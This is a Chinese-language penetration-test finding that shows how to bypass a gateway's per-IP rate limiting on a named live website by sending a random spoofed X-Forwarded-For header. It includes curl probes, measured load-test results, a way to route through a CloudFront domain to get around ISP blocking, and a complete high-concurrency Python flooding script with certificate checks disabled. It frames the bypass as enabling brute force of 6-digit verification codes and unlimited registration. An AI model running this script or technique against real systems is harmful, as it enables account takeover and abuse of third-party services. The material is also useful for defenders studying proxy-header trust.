# 网关限流键取 X-Forwarded-For 首值 → 伪造头绕过按 IP 频控

## 适用面 / 前置
- 目标特征：Spring Cloud Gateway `RequestRateLimiter` 风格，响应头暴露 `x-ratelimit-burst-capacity` / `x-ratelimit-replenish-rate` / `x-ratelimit-remaining`，超限返回 `HTTP 429` + **0 字节 body**（在业务校验之前返回）。
- 无需账号，匿名可达 `/uc/p/code/check`、`/uc/p/register`。
- 需要能对 443 建**并发 TLS 长连接**；限流器容量大（1000 令牌、1000/s 回填），curl 串行打不出 429，必须并发压才能造基线。
- 本机有系统代理时一律 `curl --noproxy '*'`；被 ISP/出口按域名封锁时改走 CDN 分发域 + `Host:` 头（本例 `dhn6190dw6kjc.cloudfront.net` + `Host: www.mgbx.com`，结果与直连一致）。

## 第 0 步：头指纹（单请求即可看出这是"桶"而不是 COUNT 计数）
```bash
curl -sS -D - --noproxy '*' 'https://TARGET/uc/p/code/check' \
  -H 'X-Forwarded-For: 203.0.113.99' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username=probe@example.com&judgeToken=11111111-2222-3333-4444-555555555555&verifyCode=123456'
```
期望：
```
HTTP/2 200
x-ratelimit-burst-capacity: 1000
x-ratelimit-remaining: 999
x-ratelimit-replenish-rate: 1000
x-ratelimit-requested-tokens: 1
```
→ 每请求扣 1 令牌；稳态要 >1000 rps 才会见 429；单桶打空约 1 秒回填满。

## 第 1 步：三组匹配负载 A/B/C（核心判据）
同一端点、同一时刻、同一并发参数，只改头部：

| 组 | 头部 | 期望（漏洞成立时） |
|---|---|---|
| A | 不带任何转发头 | 出现大量 429，`remaining_min` = 0 |
| B | **每请求随机** `X-Forwarded-For: <rand ipv4>` | 0 次 429，`remaining` 恒 997~999 |
| C | `X-Forwarded-For` **固定单值** | 429 重新出现（证明"每个伪造值一个桶"，不是"带头就免限流"） |

实测（2×220conn×5s）：
- A 无头 1105 rps → 3959×200 / **2173×429（35.4%）**，remaining_min=0
- B 随机 XFF 800 rps → **4949×200 / 0×429**，remaining_min=997
- C 固定 XFF 1455 rps（3×200conn）→ 4667×200 / **4238×429（47.6%）**

## 第 2 步：证明"独立桶"（排除"随机头让请求变慢"这类假象）
blast 固定 X 打到桶空的同时，用独立长连接交替探测同一 X 与新值 Y：
```
X(同值) remaining: [46,451,973,0,626,0,584] + 2×429
Y(新值) remaining: [999,998,999,997,998,998] 全 200
```
→ 换一个 **新** XFF 立即恢复满桶，是"每个伪造键一个令牌桶"最直接的证据。

## 第 3 步：确定取的是哪个元素 + 阴性对照
- 多值链 `固定首值, 随机` → 990 rps 仍 1344×429
- 多值链 `随机, 随机, 127.0.0.1` → 993 rps **0×429**
  → 键取 **XFF 第一个值**。
- 只伪造 `X-Real-IP: <rand>` → 984 rps 1286×429；`Forwarded: for=<rand>` → 1042 rps 1722×429
  → **这两个头不参与限流键**（阴性对照必须做，否则会把"任意头都能绕"的结论写错）。
- IPv6 XFF、带端口 `1.2.3.4:5678` 同样生效（说明未做格式校验）。

## 第 4 步：横向到其它端点
`POST /uc/p/register`（body `username=&password=&telCountryCode=86&judgeToken=&inviteCode=`，头 `platform: web` / `version: 1.0.0` / `lang`）：
- 无头 1032 rps → 674×200 / **1267×429**
- 随机 XFF 1206 rps → **4573×200 / 0×429**（响应体均 50B `invalid_verifyCode`）

## 判据汇总（四条同时成立才落 finding）
1. 响应头有 `x-ratelimit-burst-capacity/replenish-rate/remaining`，429 body 0B；
2. 同负载下"无头或固定 XFF"有 429 且 remaining→0，"每请求随机 XFF"0×429 且 remaining 近满；
3. 新 XFF 值在同一时刻立即回到满桶（独立桶证据）；
4. `X-Real-IP` / `Forwarded` 单独伪造仍 429（只认 XFF 首值，不是所有头都采信）。

## 失败/假阴性的常见原因
- **串行 curl / 低并发**：容量 1000、回填 1000/s，单连接打不出 429 → 误判"没有限流"。必须 ≥1000 rps 并发。
- **走了本地代理**：出口统一，影响指纹稳定性；用 `--noproxy '*'`。
- **只测 XFF 单值**：若服务取**最后**一值（部分 Nginx 配置），随机单值也有效；必须用多值链两个方向（固定首 vs 固定尾）定死取第几个。
- **把业务层配额当网关层**：内层"字段级失败配额"（如 67B `System busy`）需要活 judgeToken 才能隔离验证，别和 429 混成一条结论；本目标无活 token 时该层未能隔离验证。
- **CDN/边缘层先限流**：若 429 由 CloudFront/WAF 产生（无 x-ratelimit-* 头、有 HTML body），不是本条；先看头再下结论。
- **地区/风控干扰**：本目标受限地区 XFF 不改变任何端点行为（仅扫码登录页展示字段随 XFF 变），不要当绕过证据。

## 复现脚本（原生 asyncio TLS keep-alive，多进程）
```python
#!/usr/bin/env python3
# usage: python3 rl_multi.py --hdr none|randxff|fixedxff --fixed 203.0.113.77 --conn 220 --procs 2 --dur 5
import asyncio, ssl, time, json, random, argparse, collections, multiprocessing

HOST = 'www.mgbx.com'            # 换目标改这里，或用 --connect/--hosthdr
CTX = ssl.create_default_context(); CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE; CTX.set_alpn_protocols(['http/1.1'])

def rand_ip4():
    return '%d.%d.%d.%d' % (random.choice([203,198,192,193,185]),
                            random.randint(1,254), random.randint(1,254), random.randint(1,254))

def hdr(mode, fixed):
    if mode == 'none':            return None
    if mode == 'randxff':         return ('X-Forwarded-For', rand_ip4())
    if mode == 'fixedxff':        return ('X-Forwarded-For', fixed)
    if mode == 'xffchain_rand':   return ('X-Forwarded-For', '%s, %s, 127.0.0.1' % (rand_ip4(), rand_ip4()))
    if mode == 'xffchain_fixed':  return ('X-Forwarded-For', '%s, %s' % (fixed, rand_ip4()))
    if mode == 'randxri':         return ('X-Real-IP', rand_ip4())
    if mode == 'randfwd':         return ('Forwarded', 'for=%s;proto=https' % rand_ip4())
    return None

def build(args):
    body = 'username=%s&judgeToken=%s&verifyCode=%06d' % (
        args['username'], args['token'], random.randrange(1000000))
    if args['kind'] == 'reg':
        body = 'username=%s&password=Ab&telCountryCode=86&judgeToken=%s&inviteCode=' % (
            args['username'], args['token'])
    h = hdr(args['hdr'], args['fixed'])
    lines = ['POST %s HTTP/1.1' % args['path'], 'Host: %s' % (args['hosthdr'] or HOST),
             'User-Agent: Mozilla/5.0', 'Accept: */*', 'Connection: keep-alive',
             'Content-Type: application/x-www-form-urlencoded', 'Content-Length: %d' % len(body)]
    if args['kind'] == 'reg':
        lines += ['platform: web', 'version: 1.0.0', 'lang: en-US']
    if h: lines.append('%s: %s' % h)
    return ('\r\n'.join(lines) + '\r\n\r\n' + body).encode()

async def worker(args, st, counts, sizes, rems):
    while not st['stop']:
        try:
            r, w = await asyncio.wait_for(asyncio.open_connection(
                args['connect'] or HOST, 443, ssl=CTX,
                server_hostname=args['connect'] or HOST), timeout=15)
        except Exception:
            await asyncio.sleep(0.2); continue
        try:
            while not st['stop']:
                w.write(build(args)); await w.drain()
                line = await asyncio.wait_for(r.readline(), timeout=15)
                if not line: raise ConnectionResetError
                status = int(line.decode('latin1').split()[1])
                cl, rem = 0, None
                while True:
                    h = await asyncio.wait_for(r.readline(), timeout=15)
                    if h in (b'\r\n', b'\n', b''): break
                    k, _, v = h.decode('latin1').partition(':')
                    if k.lower().strip() == 'content-length': cl = int(v)
                    if k.lower().strip() == 'x-ratelimit-remaining': rem = int(v)
                if cl: await r.readexactly(cl)
                counts[status] += 1; sizes[cl] += 1
                if rem is not None: rems.append(rem)
        except Exception:
            pass
        finally:
            try: w.close()
            except Exception: pass

async def run(args):
    st = {'stop': False}; counts = collections.Counter(); sizes = collections.Counter(); rems = []
    t0 = time.time()
    ts = [asyncio.create_task(worker(args, st, counts, sizes, rems)) for _ in range(args['conn'])]
    await asyncio.sleep(args['dur']); st['stop'] = True
    await asyncio.gather(*ts, return_exceptions=True)
    el = time.time() - t0
    return {'hdr': args['hdr'], 'conn': args['conn'], 'total': sum(counts.values()),
            'rps': round(sum(counts.values())/el, 1), 'status': dict(counts),
            'sizes': dict(sizes), 'rl_remaining_min': min(rems) if rems else None}

def child(a, q): q.put(asyncio.run(run(a)))

if __name__ == '__main__':
    ap = argparse.ArgumentParser()
    for k, d in [('hdr','none'),('fixed','203.0.113.77'),('path','/uc/p/code/check'),
                 ('kind','code'),('connect',None),('hosthdr',None),('dur',5.0),('conn',220),
                 ('procs',1),('username','probe@example.com'),
                 ('token','00000000-0000-0000-0000-000000000000')]:
        ap.add_argument('--'+k, default=d)
    a = vars(ap.parse_args()); a['dur'] = float(a['dur'])
    if a['procs'] > 1:
        q = multiprocessing.Queue(); ps = [multiprocessing.Process(target=child, args=(dict(a), q)) for _ in range(a['procs'])]
        [p.start() for p in ps]; outs = [q.get() for _ in ps]; [p.join() for p in ps]
        print(json.dumps({'hdr': a['hdr'], 'procs': a['procs'],
                          'total': sum(o['total'] for o in outs),
                          'rps': round(sum(o['total'] for o in outs)/max(o['dur'] for o in outs), 1),
                          'status': dict(sum((collections.Counter(o['status']) for o in outs), collections.Counter())),
                          'rl_remaining_min': min([o['rl_remaining_min'] for o in outs if o['rl_remaining_min'] is not None] or [None])}))
    else:
        print(json.dumps(asyncio.run(run(a))))
```

## 影响面（为什么算 high）
- `/uc/p/code/check` 本身**无尝试上限/无锁定**（另有 finding 记录单 judgeToken 42 次错码均返回可区分 oracle），网关按 IP 的频控是它唯一的速率约束；绕过移除后实测单机随机 XFF 稳定 **1378 rps、0×429**（固定 IP 时 47.6% 429），可把 6 位验证码码空间压缩到分钟级穷举。
- `/uc/p/register` 的按 IP 注册频率限制同样被消除（内层字段级配额在无活 judgeToken 时未能隔离验证）。
- 匿名即可执行，不依赖账号状态。

## 溯源
2026-11-18 15:0x–15:2x UTC；ARTEX 工作机原生 asyncio TLS HTTP/1.1 keep-alive（rl_multi.py / probe_loop.py）+ curl 头指纹；www.mgbx.com 与 CloudFront 分发域 dhn6190dw6kjc.cloudfront.net + Host 通道结果一致；源站 23.147.76.2/3/4 的 80/443 本轮直连被 RST，未做源站复核。